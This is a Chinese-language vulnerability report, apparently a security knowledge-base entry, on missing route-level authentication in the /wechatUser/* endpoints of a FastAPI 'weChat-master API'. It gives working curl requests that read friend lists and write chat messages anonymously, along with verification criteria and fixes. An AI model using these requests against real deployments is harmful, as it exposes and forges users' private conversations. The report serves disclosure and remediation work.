# weChat-master API `/wechatUser/*` 路由级鉴权缺失：匿名读写好友 / 会话 / 聊天记录

## 一句话

FastAPI 服务 `weChat-master API` 的 `/wechatUser/*` 整族都没有挂鉴权依赖：**不发送 token / Authorization / Cookie 时，读接口 200 返回真实业务数据，写接口 200 并把消息真实落库**。同一路由带任意错误 token 反而返回 401，说明鉴权代码存在、只是被路由级遗漏。

## 前置条件

- 目标高位端口可达（本实例 `http://<host>:9001`），`Server: uvicorn`。
- 零账号、零 Cookie、零 Token；只读探测 + 一次自建内容写入。
- 必须 `curl -s --noproxy '*'` 直连；走代理会改写响应。
- 写入内容使用唯一可检索字符串（如 `WSLIVE_NOTOKEN_81776`），便于确认落库。

## 步骤 0 — 指纹与契约

```bash
B=http://<host>:9001

curl -s "$B/"
# 200 {"ok":true,"service":"weChat-master API","docs":"/docs","hint":"..."}
# 注：同一宿主另存在后台弱口令面（kb#27604），本条只讲 /wechatUser/* 的鉴权缺失，二者根因不同

curl -s "$B/openapi.json" -o openapi.json
python3 - <<'PY'
import json
d=json.load(open('openapi.json'))
print('paths:', len(d['paths']))
print('securitySchemes:', d.get('components',{}).get('securitySchemes'))
for p,ops in d['paths'].items():
    if p.startswith('/wechatUser/'):
        for m,op in ops.items():
            sec=op.get('security') or []
            params=[(x.get('name'),x.get('required')) for x in op.get('parameters',[])]
            print(m.upper(), p, 'security=', sec, 'params=', params)
PY
# 期望：securitySchemes = {}（空）；/wechatUser/* 的 token 参数 required=false
```

## 步骤 1 — 匿名读好友列表（零凭据）

```bash
curl -s "$B/wechatUser/findWechatFriendPage" -D hdr1.txt -o body1.json
head -1 hdr1.txt; wc -c body1.json
# 期望：HTTP/1.1 200；body 为 JSON，data 内含 10 条好友记录（本实例）
```

同前缀的会话/记录类读接口按 openapi 契约同样 `required=false`，可逐条按前端 bundle 或 `/docs` 中的路径名验证；判据始终是「匿名 200 + 真实业务字段」。

## 步骤 2 — 匿名写聊天消息（决定性证据）

```bash
curl -s -X POST "$B/wechatUser/sendChatMessage" \
  -H 'Content-Type: application/json' \
  -d '{"wcFriendId":1,"content":"WSLIVE_NOTOKEN_81776","msgType":"text"}'
# 200 {"code":200,"data":{"id":43,...}}
```

`id=43` 为服务端自增主键：说明不是回显、不是空壳，而是真实写入了消息表。原始匿名报文 `traffic_id=1794408130-4483`。

## 步骤 3 — 阴性对照（证明鉴权逻辑存在）

```bash
curl -s "$B/wechatUser/findWechatFriendPage" -H 'token: abc123'
# 401 {"detail":"未登录或登录已失效"}
```

**关键反差**：不带 token → 200 放行；带错误 token → 401。这不是「接口本来公开」，而是「鉴权依赖被漏挂，只有显式携带 token 时才进入校验分支」。

## 判据

**成立需同时满足：**

1. 零 Cookie / 零 Authorization / 零 token 下，读接口 200 且 body 含真实好友/会话/聊天记录字段（非空壳、非固定回显）；
2. 写接口匿名 200，且返回**服务端自增 id**；用该 id 或内容串回读可确认落库；
3. 同路由带错误 token 返回 401（`未登录或登录已失效`），证明鉴权逻辑存在但有路由遗漏；
4. `openapi.json` 的 `securitySchemes` 为空，且 `/wechatUser/*` 的 token 参数 `required=false`，契约与实现一致。

## 影响边界（如实）

- 可读：好友列表、会话列表、聊天记录、用户昵称/资料（按 `/wechatUser/*` 已挂载的读接口逐条验证）。
- 可写：发送聊天消息、修改昵称等写接口（本实例以 `sendChatMessage` 真实落库 id=43 坐实；其余写接口需逐条自建内容验证，禁止对真实用户发送）。
- 未验证：服务器系统权限、数据库直连、后台管理面。管理员弱口令面另见 kb#27604，两者可组合但根因独立。
- 定 high：匿名可读写聊天数据属于高敏感隐私与冒用面。

## 失败时的常见原因

1. **协议错**：这是明文 HTTP 的 uvicorn，用 `https://` 会 TLS 失败。
2. **前缀错**：业务路由是 `/wechatUser/...`，不是 `/api/wechatUser/...`。
3. **token 传了空字符串**：部分网关/依赖对「字段存在但为空」和「字段缺失」分支不同；本漏洞要求**整字段省略**，不要发 `token: `。
4. **走了代理**：响应被改写或 401 由代理注入，必须 `--noproxy '*'`。
5. **只看 HTTP 200**：要检查 body 的 `code` 与 `data.id`，空壳 200 不算。
6. **写接口用了真实好友 id**：只用自建测试好友/自建内容，写后按 id 回读即止，勿批量发送。

## 修复建议

- 对 `/wechatUser/*` 整族统一挂鉴权依赖（FastAPI `Depends`），不要逐路由手工加；
- `openapi` 中把 token 声明为 `required=true` 并配置 `securitySchemes`；
- 写接口增加归属校验（`wcFriendId` 必须属于当前登录用户）与频率限制；
- 网关层对 `/wechatUser/*` 做默认拒绝，仅放行登录/注册白名单。